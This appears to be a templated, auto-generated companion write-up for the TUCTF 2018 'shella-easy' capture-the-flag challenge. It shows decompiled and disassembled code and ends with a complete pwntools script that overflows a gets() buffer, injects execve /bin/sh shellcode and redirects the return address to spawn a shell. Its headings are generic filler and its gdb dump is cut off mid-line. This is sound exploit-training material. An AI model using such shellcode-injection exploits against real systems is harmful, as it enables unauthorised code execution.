# Tuctf 2018 shella-easy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-393FDAEA08D58F6E`
> Repository: guyinatuxedo/nightmare
> Original path: modules/06-bof_shellcode/tu18_shellaeasy/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/06-bof_shellcode/tu18_shellaeasy/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Tuctf 2018 shella-easy.

## Concept

Public write-up for Tuctf 2018 shella-easy.

## Objective

Reproduce the documented solution for Tuctf 2018 shella-easy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, file, ghidra

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file shella-easy
shella-easy: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-, for GNU/Linux 2.6.32, BuildID[sha1]=38de2077277362023aadd2209673b21577463b66, not stripped
./shella-easy
Yeah I'll have a 0xffd01f50 with a side of fries thanks
15935728
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */
/* WARNING: Removing unreachable block (ram,0x08048551) */

void main(void)

{
  char input [64];
  
  setvbuf(stdout,(char *)0x0,2,0x14);
  setvbuf(stdin,(char *)0x0,2,0x14);
  printf("Yeah I\'ll have a %p with a side of fries thanks\n",input);
  gets(input);
                    /* WARNING: Subroutine does not return */
  exit(0);
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
08048539 e8 52 fe        CALL       gets                                             char * gets(char * __s)
                 ff ff
        0804853e 83 c4 04        ADD        ESP,0x4
        08048541 81 7d f8        CMP        dword ptr [EBP + local_c],0xdeadbeef
                 ef be ad de
        08048548 74 07           JZ         LAB_08048551
        0804854a 6a 00           PUSH       0x0
        0804854c e8 4f fe        CALL       exit                                             void exit(int __status)
                 ff ff
                             -- Flow Override: CALL_RETURN (CALL_TERMINATOR)
                             LAB_08048551                                    XREF[1]:     08048548(j)  
        08048551 b8 00 00        MOV        EAX,0x0
                 00 00
        08048556 8b 5d fc        MOV        EBX,dword ptr [EBP + local_8]
        08048559 c9              LEAVE
        0804855a c3              RET

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
**************************************************************
                             *                          FUNCTION                          *
                             **************************************************************
                             undefined main()
             undefined         AL:1           
             undefined4        Stack[-0x8]:4  local_8                                 XREF[1]:     08048556(R)  
             undefined4        Stack[-0xc]:4  local_c                                 XREF[2]:     0804851b(W), 
                                                                                                   08048541(R)  
             char[64]          Stack[-0x4c]   input                                   XREF[2]:     08048522(*), 
                                                                                                   08048535(*)

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** gef➤  disas main
Dump of assembler code for function main:
   0x080484db :	push   ebp
   0x080484dc :	mov    ebp,esp
   0x080484de :	push   ebx
   0x080484df :	sub    esp,0x44
   0x080484e2 :	call   0x8048410 
   0x080484e7 :	add    ebx,0x1b19
   0x080484ed :	mov    eax,DWORD PTR [ebx-0x4]
   0x080484f3 :	mov    eax,DWORD PTR [eax]
   0x080484f5 :	push   0x14
   0x080484f7 :	push   0x2
   0x080484f9 :	push   0x0
   0x080484fb :	push   eax
   0x080484fc :	call   0x80483c0 
   0x08048501 :	add    esp,0x10
   0x08048504 :	mov    eax,DWORD PTR [ebx-0x8]
   0x0804850a :	mov    eax,DWORD PTR [eax]
   0x0804850c :	push   0x14
   0x0804850e :	push   0x2
   0x08048510 :	push   0x0
   0x08048512 :	push   eax
   0x08048513 :	call   0x80483c0 
   0x08048518 :	add    esp,0x10
   0x0804851b :	mov    DWORD PTR [ebp-0x8],0xcafebabe
   0x08048522 :	lea    eax,[ebp-0x48]
   0x08048525 :	push   eax
   0x08048526 :	lea    eax,[ebx-0x1a20]
   0x0804852c :	push   eax
   0x0804852d :	call   0x8048380 
   0x08048

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
from pwn import *

target = process('./shella-easy')
#gdb.attach(target, gdbscript = 'b *0x804853e')

# Scan in the first line of text, parse out the infoleak
leak = target.recvline()
leak = leak.strip("Yeah I'll have a ")
leak = leak.strip(" with a side of fries thanks\n")
shellcodeAdr = int(leak, 16)

# Make the payload
payload = ""
# This shellcode is from: http://shell-storm.org/shellcode/files/shellcode-827.php`
payload += "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"
payload += "0"*(0x40 - len(payload)) # Padding to the local_c variable
payload += p32(0xdeadbeef) # Overwrite the local_c variable with 0xdeadbeef
payload += "1"*8 # Padding to the return address
payload += p32(shellcodeAdr) # Overwrite the return address to point to the start of our shellcode

# Send the payload
target.sendline(payload)
target.interactive()
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/06-bof_shellcode/tu18_shellaeasy/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/06-bof_shellcode/tu18_shellaeasy/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
